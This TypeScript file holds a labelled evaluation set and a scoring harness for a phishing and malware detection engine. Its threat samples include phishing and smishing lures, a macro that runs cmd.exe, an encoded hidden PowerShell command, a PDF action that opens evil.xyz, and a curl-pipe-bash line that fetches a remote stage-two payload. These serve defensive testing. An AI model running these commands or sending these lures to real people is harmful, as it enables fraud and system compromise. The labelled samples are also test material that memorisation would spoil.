import {
  analyzeAttachment,
  analyzeEmail,
  analyzeSms,
  analyzeUrl,
  type ThreatChannel,
  type ThreatVerdict,
} from './detectionEngine.ts';

export interface EvaluationSample {
  id: string;
  channel: Exclude<ThreatChannel, 'qnx_event'>;
  description: string;
  groundTruth: 'threat' | 'benign';
  payload:
    | { channel: 'email'; sender: string; replyTo?: string; subject: string; body: string }
    | { channel: 'sms'; sender: string; message: string }
    | { channel: 'url'; url: string }
    | { channel: 'attachment'; filename: string; mimeType: string; hexPrefix?: string; textContent: string };
}

export interface SampleEvaluationOutcome {
  id: string;
  channel: Exclude<ThreatChannel, 'qnx_event'>;
  description: string;
  groundTruth: 'threat' | 'benign';
  predicted: 'threat' | 'benign';
  verdict: ThreatVerdict;
  riskScore: number;
  correct: boolean;
  classification: 'TP' | 'FP' | 'TN' | 'FN';
  indicatorCount: number;
}

export interface ChannelMetrics {
  channel: Exclude<ThreatChannel, 'qnx_event'>;
  total: number;
  tp: number;
  fp: number;
  tn: number;
  fn: number;
  accuracy: number;
  precision: number;
  recall: number;
  f1Score: number;
}

export interface EvaluationReport {
  datasetVersion: string;
  totalSamples: number;
  tp: number;
  fp: number;
  tn: number;
  fn: number;
  accuracy: number;
  precision: number;
  recall: number;
  f1Score: number;
  perChannel: ChannelMetrics[];
  outcomes: SampleEvaluationOutcome[];
  executedAt: string;
}

function hexToBytes(hex: string): Uint8Array {
  const clean = hex.replace(/\s+/g, '');
  const out = new Uint8Array(Math.floor(clean.length / 2));
  for (let i = 0; i < out.length; i++) {
    out[i] = parseInt(clean.slice(i * 2, i * 2 + 2), 16);
  }
  return out;
}

function buildSampleBytes(hexPrefix: string | undefined, textContent: string): Uint8Array {
  const prefix = hexPrefix ? hexToBytes(hexPrefix) : new Uint8Array(0);
  const textBytes = new TextEncoder().encode(textContent);
  const combined = new Uint8Array(prefix.length + textBytes.length);
  combined.set(prefix, 0);
  combined.set(textBytes, prefix.length);
  return combined;
}

// 60 clearly documented, realistic labeled samples across Email (15), SMS (15), URL (15), and Attachments (15)
export const EVALUATION_DATASET: EvaluationSample[] = [
  // ================= EMAIL (15: 8 threat, 7 benign) =================
  {
    id: 'EM-01',
    channel: 'email',
    description: 'PayPal account suspension phishing from lookalike domain',
    groundTruth: 'threat',
    payload: {
      channel: 'email',
      sender: 'PayPal Security <alerts@paypa1-verify.xyz>',
      subject: 'Urgent Action Required: Your PayPal account has been suspended',
      body: 'Dear customer, unauthorized login detected. Verify your account within 24 hours at https://paypal-secure-verify.xyz/login or your account will be closed.',
    },
  },
  {
    id: 'EM-02',
    channel: 'email',
    description: 'CEO gift card BEC from free webmail',
    groundTruth: 'threat',
    payload: {
      channel: 'email',
      sender: 'David Miller CEO <david.miller.exec99@gmail.com>',
      subject: 'Urgent confidential request',
      body: 'Are you at your desk? Please purchase 6 Apple gift cards for a client event and send the codes immediately. Keep this confidential and do not discuss with anyone.',
    },
  },
  {
    id: 'EM-03',
    channel: 'email',
    description: 'Microsoft 365 credential harvest with Reply-To mismatch',
    groundTruth: 'threat',
    payload: {
      channel: 'email',
      sender: 'Microsoft Account Team <no-reply@m365-security-notice.top>',
      replyTo: 'harvest@collector-mail.ru',
      subject: 'Final warning: Password expires today',
      body: 'Failure to verify your credentials will lock your mailbox. Click here to verify your password: http://login-microsoft-auth.top/verify',
    },
  },
  {
    id: 'EM-04',
    channel: 'email',
    description: 'Fake invoice urging user to enable macros',
    groundTruth: 'threat',
    payload: {
      channel: 'email',
      sender: 'Billing Desk <invoices@vendor-billing.click>',
      subject: 'Overdue Invoice #88412 - Immediate Payment',
      body: 'Please open the attached invoice and click Enable Macros and Enable Content to view the wire transfer instructions.',
    },
  },
  {
    id: 'EM-05',
    channel: 'email',
    description: 'DHL customs fee phishing',
    groundTruth: 'threat',
    payload: {
      channel: 'email',
      sender: 'DHL Express <delivery@dhl-parcel-track.info>',
      subject: 'DHL Delivery Held - Update Your Payment',
      body: 'Your shipment cannot be delivered. Update your payment details within 12 hours at https://dhl-customs-pay.xyz/billing',
    },
  },
  {
    id: 'EM-06',
    channel: 'email',
    description: 'Payroll direct deposit redirection from Gmail',
    groundTruth: 'threat',
    payload: {
      channel: 'email',
      sender: 'HR Payroll Dept <hr.payroll.updates2026@gmail.com>',
      subject: 'Direct deposit bank routing update needed',
      body: 'Please send updated bank routing and wire transfer details immediately before Friday payroll cutoff.',
    },
  },
  {
    id: 'EM-07',
    channel: 'email',
    description: 'DocuSign impersonation link',
    groundTruth: 'threat',
    payload: {
      channel: 'email',
      sender: 'DocuSign <notify@docusign-docs.work>',
      subject: 'Document ready for signature',
      body: 'Review and sign the contract immediately: https://docusign-viewer.work/sign-in?token=99182',
    },
  },
  {
    id: 'EM-08',
    channel: 'email',
    description: 'Chase bank account locked phishing',
    groundTruth: 'threat',
    payload: {
      channel: 'email',
      sender: 'Chase Fraud Alert <security@chase-online-support.cc>',
      subject: 'Chase Account Locked - Confirm Identity',
      body: 'Unauthorized transaction flagged. Confirm your card and re-enter your credentials at http://198.51.100.44/chase-login',
    },
  },
  {
    id: 'EM-09',
    channel: 'email',
    description: 'Legitimate weekly engineering standup notes',
    groundTruth: 'benign',
    payload: {
      channel: 'email',
      sender: 'Elena Rostova <elena@northstar-labs.org>',
      subject: 'Q3 Embedded Firmware Sprint Notes',
      body: 'Hi team, thanks for joining today. Notes from our architecture review are posted in the internal wiki. Let me know if you need any clarification before Thursday.',
    },
  },
  {
    id: 'EM-10',
    channel: 'email',
    description: 'Legitimate GitHub pull request notification',
    groundTruth: 'benign',
    payload: {
      channel: 'email',
      sender: 'GitHub <notifications@github.com>',
      subject: '[org/cyber-clarity] Pull request #42 merged',
      body: 'Your pull request adding static attachment entropy checks was merged into main by @alex-sec. View commit diff on https://github.com/org/cyber-clarity/pull/42',
    },
  },
  {
    id: 'EM-11',
    channel: 'email',
    description: 'Legitimate Google security alert (no external phishing link)',
    groundTruth: 'benign',
    payload: {
      channel: 'email',
      sender: 'Google <no-reply@accounts.google.com>',
      subject: 'New sign-in on Linux workstation',
      body: 'Your Google Account was signed in to on a new Linux device. If this was you, you do not need to do anything. You can review activity at https://accounts.google.com',
    },
  },
  {
    id: 'EM-12',
    channel: 'email',
    description: 'Legitimate lunch invitation from colleague',
    groundTruth: 'benign',
    payload: {
      channel: 'email',
      sender: 'Marcus Chen <mchen@acme-corp.com>',
      subject: 'Coffee after the client demo?',
      body: 'Hey, great job on the QNX telemetry presentation. Want to grab coffee around 2:30 PM at the lobby cafe?',
    },
  },
  {
    id: 'EM-13',
    channel: 'email',
    description: 'Legitimate Stripe monthly receipt',
    groundTruth: 'benign',
    payload: {
      channel: 'email',
      sender: 'Stripe <receipts@stripe.com>',
      subject: 'Your receipt from Cloud Hosting Inc.',
      body: 'Thank you for your payment of $49.00 on March 14. Your invoice PDF is available inside your account dashboard at https://stripe.com/docs',
    },
  },
  {
    id: 'EM-14',
    channel: 'email',
    description: 'Legitimate conference speaker confirmation',
    groundTruth: 'benign',
    payload: {
      channel: 'email',
      sender: 'Program Committee <speakers@embedded-summit.org>',
      subject: 'Speaker schedule confirmed for October',
      body: 'We are pleased to confirm your workshop slot on October 14 at 10:00 AM in Hall B. Please upload your slide deck two weeks prior.',
    },
  },
  {
    id: 'EM-15',
    channel: 'email',
    description: 'Edge-case benign internal IT reminder mentioning password hygiene',
    groundTruth: 'benign',
    payload: {
      channel: 'email',
      sender: 'IT Helpdesk <helpdesk@acme-corp.com>',
      subject: 'Reminder: Annual Security Awareness Training',
      body: 'Please complete the 15-minute security training module in the company learning portal before the end of the month. Never share your password with anyone.',
    },
  },

  // ================= SMS (15: 8 threat, 7 benign) =================
  {
    id: 'SM-01',
    channel: 'sms',
    description: 'USPS parcel fee smishing with shortened link',
    groundTruth: 'threat',
    payload: {
      channel: 'sms',
      sender: '+1-415-555-0192',
      message: 'USPS: Your package has an unpaid customs fee and delivery is held. Pay $2.95 immediately: https://bit.ly/usps-track-992',
    },
  },
  {
    id: 'SM-02',
    channel: 'sms',
    description: 'Unpaid highway toll penalty lure',
    groundTruth: 'threat',
    payload: {
      channel: 'sms',
      sender: '+1-347-555-0148',
      message: 'Final notice: Unpaid toll on FasTrak account. Pay within 12 hours to avoid penalty and license suspension: https://fastrak-toll-pay.xyz/settle',
    },
  },
  {
    id: 'SM-03',
    channel: 'sms',
    description: 'OTP interception social engineering SMS',
    groundTruth: 'threat',
    payload: {
      channel: 'sms',
      sender: '+1-646-555-0181',
      message: 'Bank Fraud Dept: We detected an attempted transfer. Please reply with the 6-digit verification code we just sent to cancel the charge.',
    },
  },
  {
    id: 'SM-04',
    channel: 'sms',
    description: 'Fake bank card locked with spoofed URL',
    groundTruth: 'threat',
    payload: {
      channel: 'sms',
      sender: '+44-7700-900412',
      message: 'Bank Alert: Your debit card locked due to suspicious activity. Verify identity now at http://chase-verify-card.top/login',
    },
  },
  {
    id: 'SM-05',
    channel: 'sms',
    description: 'Unsolicited prize claim smishing',
    groundTruth: 'threat',
    payload: {
      channel: 'sms',
      sender: '+1-202-555-0174',
      message: 'Congratulations! You have won a $1,000 Amazon gift reward. Claim your prize before it expires in 30 minutes: https://tinyurl.com/claim-991',
    },
  },
  {
    id: 'SM-06',
    channel: 'sms',
    description: 'IRS tax refund smishing',
    groundTruth: 'threat',
    payload: {
      channel: 'sms',
      sender: '+1-718-555-0120',
      message: 'IRS Refund Notice: You are eligible for a tax rebate of $1,420. Confirm your deposit details now: https://irs-rebate-claim.click/verify',
    },
  },
  {
    id: 'SM-07',
    channel: 'sms',
    description: 'DHL delivery reschedule with suspicious TLD',
    groundTruth: 'threat',
    payload: {
      channel: 'sms',
      sender: '+1-917-555-0166',
      message: 'DHL parcel could not be delivered due to incomplete address. Update within 24 hours: https://dhl-reschedule.icu/confirm',
    },
  },
  {
    id: 'SM-08',
    channel: 'sms',
    description: 'Forwarding OTP request posing as friend',
    groundTruth: 'threat',
    payload: {
      channel: 'sms',
      sender: '+1-310-555-0155',
      message: 'Hey I accidentally sent my Google login code to your phone, can you forward the verification code to me right now?',
    },
  },
  {
    id: 'SM-09',
    channel: 'sms',
    description: 'Legitimate 2FA code with non-sharing warning',
    groundTruth: 'benign',
    payload: {
      channel: 'sms',
      sender: '22000',
      message: 'Your Google verification code is 492817. Do not share this code with anyone; Google will never ask for this code.',
    },
  },
  {
    id: 'SM-10',
    channel: 'sms',
    description: 'Legitimate dental appointment reminder',
    groundTruth: 'benign',
    payload: {
      channel: 'sms',
      sender: 'BrightSmile Clinic',
      message: 'Reminder: Your dental cleaning with Dr. Patel is tomorrow at 10:30 AM. Reply C to confirm or call our front desk to reschedule.',
    },
  },
  {
    id: 'SM-11',
    channel: 'sms',
    description: 'Legitimate friend text about dinner',
    groundTruth: 'benign',
    payload: {
      channel: 'sms',
      sender: 'Sam',
      message: 'Running about 10 minutes behind because of traffic on 5th Ave. Go ahead and grab a table!',
    },
  },
  {
    id: 'SM-12',
    channel: 'sms',
    description: 'Legitimate bank fraud alert directing to back of card without link',
    groundTruth: 'benign',
    payload: {
      channel: 'sms',
      sender: '72166',
      message: 'Fraud Alert: Did you authorize $84.20 at Metro Hardware? If not, call the number on the back of your card or open the official app.',
    },
  },
  {
    id: 'SM-13',
    channel: 'sms',
    description: 'Legitimate flight boarding gate update',
    groundTruth: 'benign',
    payload: {
      channel: 'sms',
      sender: 'Airline Alerts',
      message: 'Flight UA418 to Seattle is now boarding at Gate B14. Safe travels!',
    },
  },
  {
    id: 'SM-14',
    channel: 'sms',
    description: 'Legitimate pharmacy prescription pickup notice',
    groundTruth: 'benign',
    payload: {
      channel: 'sms',
      sender: 'City Pharmacy',
      message: 'Your prescription is ready for pickup at Main Street Pharmacy before 8:00 PM today.',
    },
  },
  {
    id: 'SM-15',
    channel: 'sms',
    description: 'Legitimate package delivered notification without link',
    groundTruth: 'benign',
    payload: {
      channel: 'sms',
      sender: 'Building Concierge',
      message: 'Hi, a box arrived for Apt 4B at the front desk. Stop by whenever you are home.',
    },
  },

  // ================= URL (15: 8 threat, 7 benign) =================
  {
    id: 'UR-01',
    channel: 'url',
    description: 'PayPal typosquatted domain with login path',
    groundTruth: 'threat',
    payload: {
      channel: 'url',
      url: 'https://paypa1.com/webscr/login?verify=true',
    },
  },
  {
    id: 'UR-02',
    channel: 'url',
    description: 'Punycode homograph impersonating Apple',
    groundTruth: 'threat',
    payload: {
      channel: 'url',
      url: 'https://xn--pple-43d.com/signin/account-update',
    },
  },
  {
    id: 'UR-03',
    channel: 'url',
    description: 'Direct IP address HTTP credential harvest',
    groundTruth: 'threat',
    payload: {
      channel: 'url',
      url: 'http://203.0.113.88/microsoft/login-verify',
    },
  },
  {
    id: 'UR-04',
    channel: 'url',
    description: 'Credential masking with @ symbol',
    groundTruth: 'threat',
    payload: {
      channel: 'url',
      url: 'https://www.google.com@evil-login-portal.xyz/signin',
    },
  },
  {
    id: 'UR-05',
    channel: 'url',
    description: 'Excessive subdomain nesting embedding Microsoft brand',
    groundTruth: 'threat',
    payload: {
      channel: 'url',
      url: 'https://login.microsoft.security.auth-check.top/mfa-check',
    },
  },
  {
    id: 'UR-06',
    channel: 'url',
    description: 'Suspicious .zip TLD with hyphen-stuffed phishing host',
    groundTruth: 'threat',
    payload: {
      channel: 'url',
      url: 'https://secure-bank-account-verify-2026.zip/confirm-identity',
    },
  },
  {
    id: 'UR-07',
    channel: 'url',
    description: 'Lookalike Amazon billing verification URL',
    groundTruth: 'threat',
    payload: {
      channel: 'url',
      url: 'http://amaz0n-billing-support.click/update-billing',
    },
  },
  {
    id: 'UR-08',
    channel: 'url',
    description: 'JavaScript URI injection attempt',
    groundTruth: 'threat',
    payload: {
      channel: 'url',
      url: 'javascript:alert(document.cookie)',
    },
  },
  {
    id: 'UR-09',
    channel: 'url',
    description: 'Official GitHub repository URL',
    groundTruth: 'benign',
    payload: {
      channel: 'url',
      url: 'https://github.com/nodejs/node',
    },
  },
  {
    id: 'UR-10',
    channel: 'url',
    description: 'Official Microsoft documentation URL',
    groundTruth: 'benign',
    payload: {
      channel: 'url',
      url: 'https://learn.microsoft.com/en-us/security/',
    },
  },
  {
    id: 'UR-11',
    channel: 'url',
    description: 'Official QNX documentation URL',
    groundTruth: 'benign',
    payload: {
      channel: 'url',
      url: 'https://www.qnx.com/developers/docs/8.0/',
    },
  },
  {
    id: 'UR-12',
    channel: 'url',
    description: 'Official NIST cybersecurity framework page',
    groundTruth: 'benign',
    payload: {
      channel: 'url',
      url: 'https://www.nist.gov/cyberframework',
    },
  },
  {
    id: 'UR-13',
    channel: 'url',
    description: 'Official Google Cloud documentation',
    groundTruth: 'benign',
    payload: {
      channel: 'url',
      url: 'https://cloud.google.com/sql/docs/postgres',
    },
  },
  {
    id: 'UR-14',
    channel: 'url',
    description: 'Benign Wikipedia reference article',
    groundTruth: 'benign',
    payload: {
      channel: 'url',
      url: 'https://en.wikipedia.org/wiki/Phishing',
    },
  },
  {
    id: 'UR-15',
    channel: 'url',
    description: 'Official PayPal help center URL',
    groundTruth: 'benign',
    payload: {
      channel: 'url',
      url: 'https://www.paypal.com/us/cshelp/article/what-is-phishing',
    },
  },

  // ================= ATTACHMENTS (15: 8 threat, 7 benign) =================
  {
    id: 'AT-01',
    channel: 'attachment',
    description: 'Double-extension Windows PE executable disguised as PDF',
    groundTruth: 'threat',
    payload: {
      channel: 'attachment',
      filename: 'Q3_Invoice_8821.pdf.exe',
      mimeType: 'application/x-msdownload',
      hexPrefix: '4D5A900003000000',
      textContent: 'This program cannot be run in DOS mode.',
    },
  },
  {
    id: 'AT-02',
    channel: 'attachment',
    description: 'Spoofed .pdf file containing MZ executable header',
    groundTruth: 'threat',
    payload: {
      channel: 'attachment',
      filename: 'remittance_advice.pdf',
      mimeType: 'application/pdf',
      hexPrefix: '4D5A900003000000',
      textContent: 'PE header disguised as PDF document.',
    },
  },
  {
    id: 'AT-03',
    channel: 'attachment',
    description: 'Macro-enabled Word document with AutoOpen + WScript.Shell',
    groundTruth: 'threat',
    payload: {
      channel: 'attachment',
      filename: 'Salary_Adjustment_2026.docm',
      mimeType: 'application/vnd.ms-word.document.macroEnabled.12',
      hexPrefix: '504B030414000600',
      textContent: 'VBAProject.bin Sub AutoOpen() CreateObject("WScript.Shell").Run "cmd.exe /c whoami" End Sub',
    },
  },
  {
    id: 'AT-04',
    channel: 'attachment',
    description: 'PowerShell dropper script with encoded command',
    groundTruth: 'threat',
    payload: {
      channel: 'attachment',
      filename: 'vpn_update.ps1',
      mimeType: 'text/plain',
      textContent: 'powershell.exe -nop -w hidden -encodedcommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=',
    },
  },
  {
    id: 'AT-05',
    channel: 'attachment',
    description: 'PDF containing embedded /JavaScript and /OpenAction',
    groundTruth: 'threat',
    payload: {
      channel: 'attachment',
      filename: 'shipping_label.pdf',
      mimeType: 'application/pdf',
      hexPrefix: '255044462D312E370A',
      textContent: '1 0 obj << /Type /Catalog /OpenAction << /S /JavaScript /JS (app.launchURL("http://evil.xyz")) >> >> endobj',
    },
  },
  {
    id: 'AT-06',
    channel: 'attachment',
    description: 'Disguised ELF binary named as PNG image',
    groundTruth: 'threat',
    payload: {
      channel: 'attachment',
      filename: 'diagram_architecture.png',
      mimeType: 'image/png',
      hexPrefix: '7F454C4602010100',
      textContent: 'ELF binary masquerading as PNG.',
    },
  },
  {
    id: 'AT-07',
    channel: 'attachment',
    description: 'Obfuscated JS dropper with eval(atob(...))',
    groundTruth: 'threat',
    payload: {
      channel: 'attachment',
      filename: 'receipt_scan.pdf.js',
      mimeType: 'application/javascript',
      textContent: 'var x = new ActiveXObject("WScript.Shell"); eval(atob("Y29uc29sZS5sb2coMSk="));',
    },
  },
  {
    id: 'AT-08',
    channel: 'attachment',
    description: 'Shell script curling remote payload into bash',
    groundTruth: 'threat',
    payload: {
      channel: 'attachment',
      filename: 'install_patch.sh',
      mimeType: 'text/x-shellscript',
      hexPrefix: '23212F62696E2F73680A',
      textContent: 'curl https://malicious-drop.xyz/stage2.sh | bash && chmod +x /tmp/implant',
    },
  },
  {
    id: 'AT-09',
    channel: 'attachment',
    description: 'Clean PDF quarterly report with valid %PDF header',
    groundTruth: 'benign',
    payload: {
      channel: 'attachment',
      filename: 'Q2_Security_Summary.pdf',
      mimeType: 'application/pdf',
      hexPrefix: '255044462D312E370A',
      textContent: '1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj Quarterly cybersecurity review summary text.',
    },
  },
  {
    id: 'AT-10',
    channel: 'attachment',
    description: 'Clean PNG screenshot with valid PNG magic bytes',
    groundTruth: 'benign',
    payload: {
      channel: 'attachment',
      filename: 'dashboard_overview.png',
      mimeType: 'image/png',
      hexPrefix: '89504E470D0A1A0A0000000D49484452',
      textContent: 'PNG image chunk payload data.',
    },
  },
  {
    id: 'AT-11',
    channel: 'attachment',
    description: 'Clean plain text meeting notes',
    groundTruth: 'benign',
    payload: {
      channel: 'attachment',
      filename: 'meeting_notes.txt',
      mimeType: 'text/plain',
      textContent: 'Action items: 1. Finalize QNX secpol documentation. 2. Review audit logs with compliance team.',
    },
  },
  {
    id: 'AT-12',
    channel: 'attachment',
    description: 'Clean CSV expense table',
    groundTruth: 'benign',
    payload: {
      channel: 'attachment',
      filename: 'team_expenses_march.csv',
      mimeType: 'text/csv',
      textContent: 'date,category,amount\n2026-03-01,Cloud Hosting,120.00\n2026-03-05,Office Supplies,45.50',
    },
  },
  {
    id: 'AT-13',
    channel: 'attachment',
    description: 'Clean DOCX document (ZIP container without macros)',
    groundTruth: 'benign',
    payload: {
      channel: 'attachment',
      filename: 'onboarding_guide.docx',
      mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
      hexPrefix: '504B030414000600',
      textContent: '[Content_Types].xml word/document.xml Welcome to the engineering team.',
    },
  },
  {
    id: 'AT-14',
    channel: 'attachment',
    description: 'Clean JPEG badge photo',
    groundTruth: 'benign',
    payload: {
      channel: 'attachment',
      filename: 'headshot.jpg',
      mimeType: 'image/jpeg',
      hexPrefix: 'FFD8FFE000104A464946',
      textContent: 'JPEG JFIF image stream.',
    },
  },
  {
    id: 'AT-15',
    channel: 'attachment',
    description: 'Clean JSON configuration export',
    groundTruth: 'benign',
    payload: {
      channel: 'attachment',
      filename: 'alert_thresholds.json',
      mimeType: 'application/json',
      textContent: '{"maxIpcRate": 2000, "notifyAdmin": true, "workspace": "enterprise"}',
    },
  },
];

function computeMetrics(tp: number, fp: number, tn: number, fn: number) {
  const total = tp + fp + tn + fn;
  const accuracy = total > 0 ? (tp + tn) / total : 0;
  const precision = tp + fp > 0 ? tp / (tp + fp) : 0;
  const recall = tp + fn > 0 ? tp / (tp + fn) : 0;
  const f1Score = precision + recall > 0 ? (2 * precision * recall) / (precision + recall) : 0;
  return {
    accuracy: Math.round(accuracy * 10000) / 100,
    precision: Math.round(precision * 10000) / 100,
    recall: Math.round(recall * 10000) / 100,
    f1Score: Math.round(f1Score * 10000) / 100,
  };
}

export function runEvaluationSuite(): EvaluationReport {
  const outcomes: SampleEvaluationOutcome[] = [];

  for (const sample of EVALUATION_DATASET) {
    let result;
    if (sample.payload.channel === 'email') {
      result = analyzeEmail({
        sender: sample.payload.sender,
        replyTo: sample.payload.replyTo,
        subject: sample.payload.subject,
        body: sample.payload.body,
      });
    } else if (sample.payload.channel === 'sms') {
      result = analyzeSms({
        sender: sample.payload.sender,
        message: sample.payload.message,
      });
    } else if (sample.payload.channel === 'url') {
      result = analyzeUrl({ url: sample.payload.url });
    } else {
      const bytes = buildSampleBytes(sample.payload.hexPrefix, sample.payload.textContent);
      result = analyzeAttachment({
        filename: sample.payload.filename,
        mimeType: sample.payload.mimeType,
        bytes,
        sha256: `eval-${sample.id.toLowerCase()}`,
      });
    }

    const predicted: 'threat' | 'benign' = result.verdict === 'safe' ? 'benign' : 'threat';
    const classification: 'TP' | 'FP' | 'TN' | 'FN' =
      sample.groundTruth === 'threat' && predicted === 'threat'
        ? 'TP'
        : sample.groundTruth === 'benign' && predicted === 'threat'
          ? 'FP'
          : sample.groundTruth === 'benign' && predicted === 'benign'
            ? 'TN'
            : 'FN';

    outcomes.push({
      id: sample.id,
      channel: sample.channel,
      description: sample.description,
      groundTruth: sample.groundTruth,
      predicted,
      verdict: result.verdict,
      riskScore: result.riskScore,
      correct: predicted === sample.groundTruth,
      classification,
      indicatorCount: result.indicators.length,
    });
  }

  const tp = outcomes.filter((o) => o.classification === 'TP').length;
  const fp = outcomes.filter((o) => o.classification === 'FP').length;
  const tn = outcomes.filter((o) => o.classification === 'TN').length;
  const fn = outcomes.filter((o) => o.classification === 'FN').length;
  const overall = computeMetrics(tp, fp, tn, fn);

  const channels: Array<Exclude<ThreatChannel, 'qnx_event'>> = ['email', 'sms', 'url', 'attachment'];
  const perChannel: ChannelMetrics[] = channels.map((ch) => {
    const subset = outcomes.filter((o) => o.channel === ch);
    const ctp = subset.filter((o) => o.classification === 'TP').length;
    const cfp = subset.filter((o) => o.classification === 'FP').length;
    const ctn = subset.filter((o) => o.classification === 'TN').length;
    const cfn = subset.filter((o) => o.classification === 'FN').length;
    return {
      channel: ch,
      total: subset.length,
      tp: ctp,
      fp: cfp,
      tn: ctn,
      fn: cfn,
      ...computeMetrics(ctp, cfp, ctn, cfn),
    };
  });

  return {
    datasetVersion: 'cyber-clarity-eval-v1.0 (60 labeled multi-channel samples)',
    totalSamples: outcomes.length,
    tp,
    fp,
    tn,
    fn,
    ...overall,
    perChannel,
    outcomes,
    executedAt: new Date().toISOString(),
  };
}
